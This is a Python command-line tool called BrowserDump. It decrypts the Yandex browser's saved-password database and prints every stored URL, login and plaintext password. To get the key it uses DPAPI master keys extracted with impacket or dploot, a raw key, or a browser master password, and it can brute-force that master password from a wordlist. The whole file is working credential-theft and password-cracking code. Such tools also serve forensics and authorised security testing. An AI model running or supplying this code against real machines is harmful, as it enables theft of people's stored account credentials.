#!/usr/bin/env python3
r"""
BrowserDump -- Decrypt Yandex Ya Passman Data locally.

Usage:
  Without Local State (DB + key A only), no browser master password:
    python3 yandex_extract.py -d "Ya Passman Data" --key-a <64 hex chars>
  With browser master password (when master password is enabled in settings):
    python3 yandex_extract.py -d "Ya Passman Data" --master-password "password"
  Bruteforce master password from a wordlist (when password is unknown):
    python3 yandex_extract.py -d "Ya Passman Data" --wordlist passwords.txt
  With Local State and DPAPI master key:
    python3 yandex_extract.py -l "Local State" -d "Ya Passman Data" -k 0x...
  Key A via dploot (no blob file -- blob extracted from Local State):
    python3 yandex_extract.py -d "Ya Passman Data" -l "Local State" --dploot-key "{GUID}:hex"
  Key A via dploot (blob file + key file or single key):
    python3 yandex_extract.py -d "Ya Passman Data" --dploot-blob blob.bin --dploot-mkfile host.mk
    python3 yandex_extract.py -d "Ya Passman Data" --dploot-blob blob.bin --dploot-key "{GUID}:hex"
  Show blob MasterKey GUID: python3 show_blob_guid.py blob.bin
"""
import argparse
import json
import base64
import logging
import sys
import sqlite3
import hashlib
import tempfile
from hashlib import sha1
from pathlib import Path

log = logging.getLogger("browserdump.yandex")

from Cryptodome.Cipher import AES, PKCS1_OAEP
from Cryptodome.Hash import SHA256
from Cryptodome.PublicKey import RSA

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from lib.dpapi import (
    extract_dpapi_blob, get_key_from_dploot_blob, get_key_from_impacket,
)

# Signature in decrypted Ya Passman keys (protobuf-like structure)
YANDEX_KEY_SIGNATURE = bytes([0x08, 0x01, 0x12, 0x20])


def derive_key_a_impacket(local_state_path: str, masterkey_hex: str) -> bytes:
    """Get key A from Local State via impacket-dpapi."""
    return get_key_from_impacket(local_state_path, masterkey_hex)


def derive_key_a_dploot(blob_path: str, mkfile_path: str = None, mk_key_line: str = None) -> bytes:
    """Get key A via dploot blob."""
    return get_key_from_dploot_blob(blob_path, mkfile_path=mkfile_path, mk_key_line=mk_key_line)


def unwrap_local_encryptor(key_a: bytes, blob: bytes) -> bytes:
    """Decrypt meta.local_encryptor_data (v10 + 96 bytes) with key A to obtain key B."""
    idx = blob.find(b"v10")
    if idx == -1:
        raise ValueError("No v10 prefix in local_encryptor_data")
    gcm = blob[idx + 3 : idx + 3 + 96]
    nonce, tag = gcm[:12], gcm[-16:]
    ciphertext = gcm[12:-16]
    cipher = AES.new(key_a, AES.MODE_GCM, nonce=nonce)
    dec = cipher.decrypt_and_verify(ciphertext, tag)
    if int.from_bytes(dec[:4], "little") != 0x20120108:
        raise ValueError("Invalid local_encryptor_data magic")
    return dec[4:36]


def get_sealed_key(cur: sqlite3.Cursor):
    """If browser master password is enabled, active_keys contains sealed_key (JSON)."""
    try:
        cur.execute("SELECT sealed_key FROM active_keys LIMIT 1")
        row = cur.fetchone()
        if not row or not row[0]:
            return None
        return json.loads(row[0])
    except (sqlite3.OperationalError, json.JSONDecodeError):
        return None


def get_key_b_from_master_password(sealed: dict, master_password: str):
    """
    Derive key B and key_id from sealed_key and the browser master password
    (PBKDF2 + RSA-OAEP decryption).
    """
    enc_enc_key = base64.b64decode(sealed["encrypted_encryption_key"])
    enc_priv_key = base64.b64decode(sealed["encrypted_private_key"])
    salt = base64.b64decode(sealed["unlock_key_salt"])
    iterations = int(sealed.get("unlock_key_iterations", 100000))
    key_id_str = sealed.get("key_id", "")
    key_id = key_id_str.encode("utf-8") if isinstance(key_id_str, str) else key_id_str

    # PBKDF2-HMAC-SHA256(master_password, salt, iterations) -> 32 bytes
    derived = hashlib.pbkdf2_hmac("sha256", master_password.encode("utf-8"), salt, iterations, dklen=32)

    # Decrypt encrypted_private_key: AES-GCM, nonce=first 12 bytes, AAD=salt
    nonce_priv = enc_priv_key[:12]
    cipher_priv = AES.new(derived, AES.MODE_GCM, nonce=nonce_priv)
    cipher_priv.update(salt)
    ct_priv = enc_priv_key[12:]
    dec_priv = cipher_priv.decrypt_and_verify(ct_priv[:-16], ct_priv[-16:])
    # Strip 5-byte Chromium/Yandex format prefix
    dec_priv = dec_priv[5:]
    rsa_key = RSA.import_key(dec_priv)

    # RSA-OAEP decrypt encrypted_encryption_key
    cipher_oaep = PKCS1_OAEP.new(rsa_key, hashAlgo=SHA256)
    dec_key = cipher_oaep.decrypt(enc_enc_key)
    if not dec_key.startswith(YANDEX_KEY_SIGNATURE):
        raise ValueError("Invalid key signature after RSA decrypt (wrong master password?)")
    key_b = dec_key[len(YANDEX_KEY_SIGNATURE) : len(YANDEX_KEY_SIGNATURE) + 32]
    return key_b, key_id


def decrypt_credential_entry(enc_key: bytes, blob: bytes, aad: bytes) -> str:
    """Decrypt a single password_value with AES-GCM and AAD (additional authenticated data)."""
    nonce = blob[:12]
    ciphertext = blob[12:-16]
    tag = blob[-16:]
    cipher = AES.new(enc_key, AES.MODE_GCM, nonce=nonce)
    cipher.update(aad)
    return cipher.decrypt_and_verify(ciphertext, tag).decode("utf-8", errors="replace")


# -- extract() API --

def extract(
    db_path: str | Path,
    key_a_hex: str | None = None,
    local_state_path: str | None = None,
    masterkey_hex: str | None = None,
    dploot_key: str | None = None,
    dploot_blob: str | None = None,
    dploot_mkfile: str | None = None,
    master_password: str | None = None,
    wordlist: str | None = None,
    verbose: bool = False,
    host: str = "",
    user: str = "",
) -> list[dict]:
    """Programmatic entry point: decrypt Yandex passwords and return structured results.

    Returns:
        List of dicts with keys: url, username, password, browser, version, host, user.
    """
    db_path = str(Path(db_path).resolve())
    if not Path(db_path).exists():
        raise FileNotFoundError("DB not found: %s" % db_path)

    conn = sqlite3.connect(db_path)
    conn.row_factory = sqlite3.Row
    cur = conn.cursor()

    sealed_key = get_sealed_key(cur)
    key_b = None
    key_id_suffix = b""
    use_master_password = False

    if sealed_key and master_password:
        key_b, key_id_suffix = get_key_b_from_master_password(sealed_key, master_password)
        use_master_password = True
    elif sealed_key and wordlist:
        wl_path = Path(wordlist)
        if not wl_path.exists():
            raise FileNotFoundError("Wordlist not found: %s" % wl_path)
        tried = 0
        with open(wl_path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                candidate = line.strip()
                if not candidate:
                    continue
                tried += 1
                if verbose or tried % 100 == 0:
                    print("    [%d] trying: %s" % (tried, candidate[:50]), file=sys.stderr)
                try:
                    key_b, key_id_suffix = get_key_b_from_master_password(sealed_key, candidate)
                    use_master_password = True
                    print("    [OK] Password #%d matched: %r" % (tried, candidate), file=sys.stderr)
                    break
                except Exception:
                    continue
        if not use_master_password:
            conn.close()
            return []
    else:
        # Key A -> key B from local_encryptor_data
        key_a = None
        if local_state_path and dploot_key and not dploot_blob:
            blob_bytes = extract_dpapi_blob(local_state_path)
            with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as tf:
                tf.write(blob_bytes)
                tmp_blob = tf.name
            try:
                key_a = derive_key_a_dploot(tmp_blob, mk_key_line=dploot_key)
            finally:
                Path(tmp_blob).unlink(missing_ok=True)
        elif local_state_path and masterkey_hex:
            key_a = derive_key_a_impacket(local_state_path, masterkey_hex)
        elif dploot_blob and (dploot_mkfile or dploot_key):
            if dploot_key and not dploot_mkfile:
                key_a = derive_key_a_dploot(dploot_blob, mk_key_line=dploot_key)
            else:
                key_a = derive_key_a_dploot(dploot_blob, dploot_mkfile)
        elif key_a_hex:
            raw = key_a_hex.strip().replace("0x", "").replace(" ", "")
            key_a = bytes.fromhex(raw[:64])
        else:
            conn.close()
            return []

        cur.execute("SELECT value FROM meta WHERE key = 'local_encryptor_data'")
        row = cur.fetchone()
        if not row:
            conn.close()
            return []
        key_b = unwrap_local_encryptor(key_a, row[0])

    cur.execute(
        "SELECT origin_url, username_element, username_value, password_element, password_value, signon_realm FROM logins"
    )
    rows = cur.fetchall()
    conn.close()

    results = []
    for r in rows:
        url = r["origin_url"] or ""
        username_el = r["username_element"] or ""
        username = r["username_value"] or ""
        password_el = r["password_element"] or ""
        pwd_blob = r["password_value"]
        realm = r["signon_realm"] or ""
        if not pwd_blob:
            continue
        if use_master_password and isinstance(pwd_blob, bytes):
            try:
                pwd_blob = base64.b64decode(pwd_blob)
            except Exception:
                pass
        elif use_master_password and isinstance(pwd_blob, str):
            try:
                pwd_blob = base64.b64decode(pwd_blob.encode("utf-8"))
            except Exception:
                pwd_blob = pwd_blob.encode("utf-8") if isinstance(pwd_blob, str) else pwd_blob
        if isinstance(pwd_blob, str):
            pwd_blob = pwd_blob.encode("utf-8")
        if len(pwd_blob) < 12 + 16:
            continue
        aad_str = f"{url}\0{username_el}\0{username}\0{password_el}\0{realm}"
        aad = sha1(aad_str.encode()).digest()
        if use_master_password:
            aad = aad + key_id_suffix
        try:
            pwd = decrypt_credential_entry(key_b, pwd_blob, aad)
            results.append({
                "url": url,
                "username": username,
                "password": pwd,
                "browser": "yandex",
                "version": "ya",
                "host": host,
                "user": user,
            })
        except Exception:
            continue

    return results


def main():
    parser = argparse.ArgumentParser(
        description="BrowserDump -- Decrypt Yandex Ya Passman Data (DB + key A or browser master password)"
    )
    parser.add_argument("-d", "--db", required=True, help="Path to Ya Passman Data (SQLite DB)")
    parser.add_argument(
        "--master-password",
        dest="master_password",
        metavar="PASSWORD",
        help="Browser master password (when enabled in settings). Uses sealed_key from active_keys.",
    )
    parser.add_argument(
        "--wordlist",
        dest="wordlist",
        metavar="FILE",
        help="Password wordlist file (one per line). Bruteforce master password until a match is found.",
    )
    parser.add_argument(
        "-v", "--verbose",
        action="store_true",
        help="During --wordlist bruteforce, print every attempt (not just every 100th).",
    )
    parser.add_argument(
        "-l", "--local-state",
        help="Path to Local State. With -k: key A via impacket. With --dploot-key: blob is extracted from Local State (--dploot-blob not needed).",
    )
    parser.add_argument("--key-a", dest="key_a_hex", metavar="HEX", help="Key A 32 bytes in hex (64 symbols)")
    parser.add_argument("-k", "--masterkey", help="DPAPI master key hex (only needed with -l/--local-state)")
    parser.add_argument(
        "--dploot-blob",
        dest="dploot_blob",
        metavar="FILE",
        help="DPAPI blob file (to obtain Key A via dploot blob). Use together with --dploot-mkfile.",
    )
    parser.add_argument(
        "--dploot-mkfile",
        dest="dploot_mkfile",
        metavar="FILE",
        help="File from dploot masterkeys -outputfile (GUID:key). Use together with --dploot-blob.",
    )
    parser.add_argument(
        "--dploot-key",
        dest="dploot_key",
        metavar="KEY",
        help='Single key in {GUID}:hex format, e.g. {7c2e9d62-a37a-4d28-a789-d0bdc0e11956}:8bc7b55... Use with --dploot-blob instead of --dploot-mkfile.',
    )
    args = parser.parse_args()

    if not args.db:
        parser.error("-d/--db is required")
    db_path = args.db.strip()
    if not Path(db_path).exists() and "\\" in db_path:
        db_path = db_path.replace("\\", "")
    if not Path(db_path).exists():
        print(f"Error: DB not found: {db_path}", file=sys.stderr)
        print("  Hint: wrap paths with spaces in quotes: -d \"/path/to/Ya Passman Data\"", file=sys.stderr)
        sys.exit(1)

    conn = sqlite3.connect(db_path)
    conn.row_factory = sqlite3.Row
    cur = conn.cursor()

    sealed_key = get_sealed_key(cur)
    key_b = None
    key_id_suffix = b""
    use_master_password = False

    if sealed_key and args.master_password:
        print("[*] Mode: master password (sealed_key from active_keys)")
        try:
            key_b, key_id_suffix = get_key_b_from_master_password(sealed_key, args.master_password)
            use_master_password = True
        except Exception as e:
            print(f"[!] Error: {e}", file=sys.stderr)
            if "wrong master password" in str(e).lower() or "signature" in str(e).lower():
                print("    Possibly incorrect master password.", file=sys.stderr)
            sys.exit(1)
        print("[OK] Key B derived from master password")
    elif sealed_key and args.wordlist:
        wl_path = Path(args.wordlist)
        if not wl_path.exists():
            print(f"Error: wordlist not found: {wl_path}", file=sys.stderr)
            sys.exit(1)
        total_lines = 0
        with open(wl_path, "r", encoding="utf-8", errors="replace") as f:
            for _ in f:
                total_lines += 1
                if total_lines > 10_000_000:
                    total_lines = None
                    break
        print("", file=sys.stderr)
        print("[*] Brute-force: master password from wordlist", file=sys.stderr)
        print(f"    Wordlist: {wl_path}" + (f"  (candidates: {total_lines})" if total_lines else "  (counting skipped)"), file=sys.stderr)
        print("    Log:", file=sys.stderr)
        tried = 0
        with open(wl_path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                candidate = line.strip()
                if not candidate:
                    continue
                tried += 1
                show_candidate = candidate if len(candidate) <= 40 else candidate[:20] + "..." + candidate[-5:]
                if args.verbose or tried % 100 == 0:
                    if total_lines:
                        print(f"    [{tried:>7} / {total_lines}] trying: {show_candidate!r}", file=sys.stderr)
                    else:
                        print(f"    [{tried:>7}] trying: {show_candidate!r}", file=sys.stderr)
                try:
                    key_b, key_id_suffix = get_key_b_from_master_password(sealed_key, candidate)
                    use_master_password = True
                    print("", file=sys.stderr)
                    print("    [OK] Cracked!", file=sys.stderr)
                    print(f"    Password #{tried}: {candidate!r}", file=sys.stderr)
                    print("", file=sys.stderr)
                    break
                except Exception:
                    continue
        if not use_master_password:
            print("", file=sys.stderr)
            print(f"    [FAIL] None of the {tried} passwords matched.", file=sys.stderr)
            sys.exit(1)
    else:
        if sealed_key and not args.master_password and not args.wordlist:
            print("DB has master password enabled (active_keys.sealed_key). Use --master-password or --wordlist.", file=sys.stderr)
            if not args.key_a_hex and not args.local_state and not (args.dploot_blob and (args.dploot_mkfile or args.dploot_key)) and not (args.local_state and args.dploot_key):
                sys.exit(1)
        if args.local_state is not None and args.dploot_key and not args.dploot_blob:
            if not Path(args.local_state).exists():
                print(f"Error: Local State not found: {args.local_state}", file=sys.stderr)
                sys.exit(1)
            print("[*] Getting key A from Local State + --dploot-key (blob from Local State)...")
            blob_bytes = extract_dpapi_blob(args.local_state)
            with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as tf:
                tf.write(blob_bytes)
                tmp_blob = tf.name
            try:
                key_a = derive_key_a_dploot(tmp_blob, mk_key_line=args.dploot_key)
            finally:
                Path(tmp_blob).unlink(missing_ok=True)
            print("[OK] Key A from dploot (blob from Local State)")
        elif args.local_state is not None and args.masterkey:
            if not Path(args.local_state).exists():
                print(f"Error: Local State not found: {args.local_state}", file=sys.stderr)
                sys.exit(1)
            print("[*] Getting key A from Local State + DPAPI master key...")
            key_a = derive_key_a_impacket(args.local_state, args.masterkey)
            print("[OK] Key A loaded")
        elif args.dploot_blob and (args.dploot_mkfile or args.dploot_key):
            if args.dploot_key and not args.dploot_mkfile:
                print("[*] Getting key A via dploot blob (--dploot-blob + --dploot-key)...")
                key_a = derive_key_a_dploot(args.dploot_blob, mk_key_line=args.dploot_key)
            else:
                print("[*] Getting key A via dploot blob (--dploot-blob + --dploot-mkfile)...")
                key_a = derive_key_a_dploot(args.dploot_blob, args.dploot_mkfile)
            print("[OK] Key A from dploot blob")
        elif args.key_a_hex:
            raw = args.key_a_hex.strip().replace("0x", "").replace(" ", "")
            if len(raw) != 64 or not all(c in "0123456789abcdefABCDEF" for c in raw):
                parser.error("--key-a must be 64 hex characters (32 bytes)")
            key_a = bytes.fromhex(raw[:64])
            print("[*] Using key A from --key-a")
        else:
            if not sealed_key and (args.master_password or args.wordlist):
                print("DB does not have master password enabled (no sealed_key in active_keys).", file=sys.stderr)
                print("Use -l and --dploot-key to decrypt via key from Local State.", file=sys.stderr)
            parser.error("Need --master-password, --wordlist, --key-a, -l with -k or --dploot-key, or --dploot-blob with --dploot-mkfile or --dploot-key")
            return
        print("[*] Reading DB, extracting key B...")
        cur.execute("SELECT value FROM meta WHERE key = 'local_encryptor_data'")
        row = cur.fetchone()
        if not row:
            print("No local_encryptor_data in meta table", file=sys.stderr)
            sys.exit(1)
        try:
            key_b = unwrap_local_encryptor(key_a, row[0])
        except ValueError as e:
            if "MAC check failed" in str(e) and sealed_key:
                print("MAC check failed. DB has master password enabled. Use --master-password or --wordlist.", file=sys.stderr)
            else:
                print(f"Error: {e}", file=sys.stderr)
            sys.exit(1)

    cur.execute(
        "SELECT origin_url, username_element, username_value, password_element, password_value, signon_realm FROM logins"
    )
    rows = cur.fetchall()
    conn.close()

    logins_decrypted = []
    for r in rows:
        url = r["origin_url"] or ""
        username_el = r["username_element"] or ""
        username = r["username_value"] or ""
        password_el = r["password_element"] or ""
        pwd_blob = r["password_value"]
        realm = r["signon_realm"] or ""
        if not pwd_blob:
            continue
        if use_master_password and isinstance(pwd_blob, bytes):
            try:
                pwd_blob = base64.b64decode(pwd_blob)
            except Exception:
                pass
        elif use_master_password and isinstance(pwd_blob, str):
            try:
                pwd_blob = base64.b64decode(pwd_blob.encode("utf-8"))
            except Exception:
                pwd_blob = pwd_blob.encode("utf-8") if isinstance(pwd_blob, str) else pwd_blob
        if isinstance(pwd_blob, str):
            pwd_blob = pwd_blob.encode("utf-8")
        if len(pwd_blob) < 12 + 16:
            continue
        aad_str = f"{url}\0{username_el}\0{username}\0{password_el}\0{realm}"
        aad = sha1(aad_str.encode()).digest()
        if use_master_password:
            aad = aad + key_id_suffix
        try:
            pwd = decrypt_credential_entry(key_b, pwd_blob, aad)
            logins_decrypted.append((url, username, pwd))
        except Exception as e:
            print(f"[skip] {url}\t{username}\terror: {e}\n", file=sys.stderr)

    print("")
    print("[*] Decrypted logins")
    print(f"    Total: {len(logins_decrypted)}")
    print("")
    print("url\tlogin\tpassword")
    print("-" * 60)
    for url, username, pwd in logins_decrypted:
        print(f"{url}\t{username}\t{pwd}\n")


if __name__ == "__main__":
    main()
